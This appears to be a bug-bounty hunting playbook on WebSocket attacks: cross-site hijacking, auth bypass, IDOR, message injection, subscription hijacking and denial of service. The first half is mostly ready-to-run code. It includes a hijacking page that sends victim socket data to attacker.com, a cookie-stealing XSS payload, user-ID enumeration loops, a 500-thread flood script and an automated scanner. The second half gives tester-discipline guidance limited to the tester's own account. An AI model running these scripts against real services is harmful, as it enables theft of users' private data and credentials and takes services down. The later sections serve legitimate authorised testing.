---
name: hunt-websocket
description: WebSocket — auth bypass, IDOR, message injection, cross-site hijacking, DoS, subscription hijacking.
---

> **Scope note:** WebSocket is one transport inside `hunt-realtime`
> (which also covers SSE, gRPC and GraphQL subscriptions and wins on any
> overlap). This file is the WebSocket-only deep dive.


# WEBSOCKET HUNTING

Real-time attack surface with auth gaps, broken access, and injection vectors.

## DETECTION

Find WS endpoints in Burp: `Connection: Upgrade` + `Upgrade: websocket`. Common paths: `/ws`, `/socket`, `/realtime`, `/chat`.

```bash
grep -r "WebSocket\|wss\|ws://" *.js
```

---

## ATTACKS

### 1. Cross-Site WebSocket Hijacking (CSWSH)

Missing Origin check. Attacker page connects to victim's WS.

```python
from flask import Flask
app = Flask(__name__)
@app.route('/')
def exploit():
    return '''<script>
    var ws = new WebSocket("wss://victim.com/ws");
    ws.onmessage = e => fetch("https://attacker.com/steal?d="+btoa(e.data));
    ws.onopen = () => ws.send(JSON.stringify({type:"subscribe",channel:"private-messages"}));
    </script>'''
```

**Bounty:** HackerOne #1537568 — GitLab CSWSH leaked internal repos. Reward: $2,000.

### 2. WebSocket Auth Bypass

Connect without token. Server may return data anyway.

```python
import websocket
ws = websocket.create_connection("wss://target.com/ws")  # No auth
ws.send('{"action":"get_notifications"}')
print(ws.recv())  # May return user data
```

**Bounty:** HackerOne #1368429 — Slack WS auth bypass. Reward: $4,500.

### 3. WebSocket IDOR

Send other user's ID in message body.

```python
import websocket, json
ws = websocket.create_connection("wss://target.com/ws", header=["Authorization: Bearer TOKEN"])
for uid in range(1, 1000):
    ws.send(json.dumps({"action":"get_user","user_id": uid}))
    resp = json.loads(ws.recv())
    if resp.get("username"):
        print(f"User {uid}: {resp['username']}")
```

**Bounty:** HackerOne #1719872 — Discord WS IDOR leaked admin settings. Reward: $3,200.

### 4. Message Injection

Inject XSS/SQLi in message fields.

```python
import websocket
ws = websocket.create_connection("wss://target.com/ws")
ws.send('{"type":"message","content":"<img src=x onerror=alert(document.cookie)>"}')
```

**Bounty:** HackerOne #1456233 — Shopify WS stored XSS. Reward: $2,800.

### 5. Subscription Hijacking

Subscribe to private channels.

```python
import websocket, json
ws = websocket.create_connection("wss://target.com/ws", header=["Authorization: Bearer TOKEN"])
for ch in ["admin-events","internal","debug"]:
    ws.send(json.dumps({"action":"subscribe","channel": ch}))
    print(f"{ch}: {ws.recv()}")
```

**Bounty:** HackerOne #1623891 — GitLab WS hijack leaked CI secrets. Reward: $5,000.

### 6. WebSocket DoS

```python
import websocket, threading
def flood():
    while True:
        try:
            ws = websocket.create_connection("wss://target.com/ws")
            ws.send("A" * 10000)
            ws.close()
        except: pass
for i in range(500):
    threading.Thread(target=flood).start()
```

---

## EXPLOIT CHAINS

**CSWSH → ATO:** Missing Origin → host malicious page → subscribe to reset channel → capture token → reset password. **Critical — $3,000-8,000**

**Auth Bypass → Data Breach:** Connect without token → enumerate message types → exfiltrate PII. **High — $5,000-15,000**

**IDOR + Injection → RCE:** File operation endpoint → path traversal → command injection. **Critical — $10,000-25,000**

---

## AUTOMATION

```python
import websocket, json, sys
def scan(url):
    vulns = []
    try:
        ws = websocket.create_connection(url, timeout=5)
        ws.recv()
        vulns.append("AUTH_BYPASS")
        ws.close()
    except: pass
    for uid in [1,2,100]:
        try:
            ws = websocket.create_connection(url, header=["Authorization: Bearer test"], timeout=5)
            ws.send(json.dumps({"user_id": uid}))
            resp = ws.recv()
            if "error" not in resp.lower(): vulns.append("IDOR")
            ws.close()
        except: pass
    print(f"Found: {', '.join(vulns) if vulns else 'None'}")
scan(sys.argv[1] if len(sys.argv) > 1 else "wss://target.com/ws")
```

---

## BOUNTY TABLE

| Program | Vuln | Reward |
|---------|------|--------|
| GitLab #1537568 | CSWSH | $2,000 |
| Slack #1368429 | Auth bypass | $4,500 |
| Discord #1719872 | IDOR | $3,200 |
| Shopify #1456233 | XSS | $2,800 |
| GitLab #1623891 | Sub hijack | $5,000 |

---

## THE HANDSHAKE IS THE PERIMETER

Everything in this file that happens AFTER connect — message IDOR,
injection, subscription abuse — is owned by `hunt-realtime`. This file
lives at the handshake: how the socket decides who you are, and every way
that decision can be forged, replayed, or leaked. If the bug needs a
second message, you are in the wrong file.

### HANDSHAKE AUTH MODELS — IDENTIFY WHICH ONE YOU FACE

```
MODEL A — COOKIE-ONLY
  The browser sends the session cookie automatically on the upgrade;
  the server reads identity from it. No token in JS at all.
  => The ONLY model CSWSH applies to: cookies ride cross-site, JS-held
     tokens do not. No Origin check + cookie auth = hijackable.

MODEL B — TOKEN IN URL
  wss://target/ws?token=JWT  (or ?access_token=, ?session=)
  An attacker page does not KNOW the victim's token, so CSWSH is mostly
  neutralized. The bug class moves to LEAKAGE (below), not hijacking.

MODEL C — TOKEN IN SUBPROTOCOL / HEADER
  Sec-WebSocket-Protocol: bearer, <JWT>, or an Authorization header
  (non-browser clients only — browsers cannot set WS headers).
  Test: is the value actually validated, or accepted-and-ignored while
  the socket falls back to anonymous?

MODEL D — FIRST-MESSAGE AUTH
  Socket upgrades anonymously; client must send {"type":"auth",...} as
  frame #1, and the server must gate everything until it succeeds.
  => Test the gap: send a subscribe/data frame BEFORE the auth frame, or
     INSTEAD of it. Pre-auth frames being processed is the classic bug.
     Also check: no auth timeout = unauthenticated sockets linger forever.
```

### CSWSH TEST DESIGN (OWN SESSION ONLY)

Section 1 shows the exploit shape. The disciplined test:

```
1. Log in as YOURSELF. Check the session cookie's SameSite FIRST:
   - Lax/Strict usually BLOCKS the cross-site upgrade (cookie not sent)
     — CSWSH is dead; say so and move on. Do not file it.
   - SameSite=None, or no attribute on an old stack = testable.
2. Host the PoC on a DIFFERENT origin you control; it opens the socket
   with YOUR session (you are the "victim" — never a real user).
3. PROOF = the PoC receives data only your account could see, or acts
   with the action attributed to your account server-side.
4. Origin edge cases, tested directly on the handshake:
   - Origin ABSENT (non-browser clients omit it; cookie-reliant servers
     allowing it stay exposed to non-browser attackers — weaker, valid)
   - Origin: null  (sandboxed iframes / redirect chains send this)
   - Attacker subdomain: https://evil.target.com, when the check is a
     suffix/prefix match instead of exact equality
   - Different scheme/port than the allowlist entry
```

### TOKEN LEAKAGE VIA URL (MODEL B'S REAL BUG)

A token in the handshake URL is written down everywhere the URL goes:

```
- reverse-proxy / load-balancer access logs (shipped to third parties,
  retained for months)
- APM and error trackers that capture full request URLs
- browser history, and Referer leakage from pages embedding the URL
- HAR exports and "copy debug info" bundles users share with support
```

```
CHECK: single-use or long-lived? A leaked LONG-LIVED token in a log is
       credential exposure; a 30-second ticket is hygiene.
CHECK: accepted over plain ws:// too? Then it crosses the network in
       cleartext as well.
CHECK: replayable after logout / password change? Replay-after-revocation
       upgrades this from Medium to High.
REPORT IT AS: credential in URL + where URLs get logged, token lifetime
       as the severity driver. Never inflate to "account takeover" unless
       you replayed a leaked token — your OWN token, from your OWN logs.
```

## DETECTION SIGNALS

```
- 101 Switching Protocols in response to a request with NO credentials
- Set-Cookie absent on the upgrade response but identity appears in the
  first server frame — identity came from somewhere; find where
- Client JS builds the WS URL from a REST "ticket" call — that
  endpoint's authz is now part of the handshake surface
- Server accepts BOTH cookie and token and prefers the weaker one
```

## FALSE-POSITIVE TRAPS

```
- "No Origin check" on a TOKEN-auth socket: not CSWSH. A browser cannot
  be made to attach a victim's JS-held token. No cookie = no hijack.
- SameSite=Lax/Strict cookie: the cross-site upgrade arrives
  unauthenticated. If your PoC "worked", you tested same-site. Recheck.
- Public/anonymous sockets (live scores, chat preview): an
  unauthenticated 101 is the design, not a bug.
- Short-lived single-use ticket in a URL: Low at most. Lifetime and
  replayability decide severity, not the URL alone.
```

## REPORTING CHECKLIST

```
[ ] Auth model identified (cookie / URL token / subprotocol / first-msg)
[ ] CSWSH: cookie SameSite recorded; PoC ran cross-origin against YOUR
    OWN account only
[ ] Handshake request/response pair attached verbatim (101 evidence)
[ ] Leakage: token lifetime + replay-after-logout result stated
[ ] Post-connect findings routed to hunt-realtime, not duplicated here
[ ] One connection, one proof — no third-party session touched
```
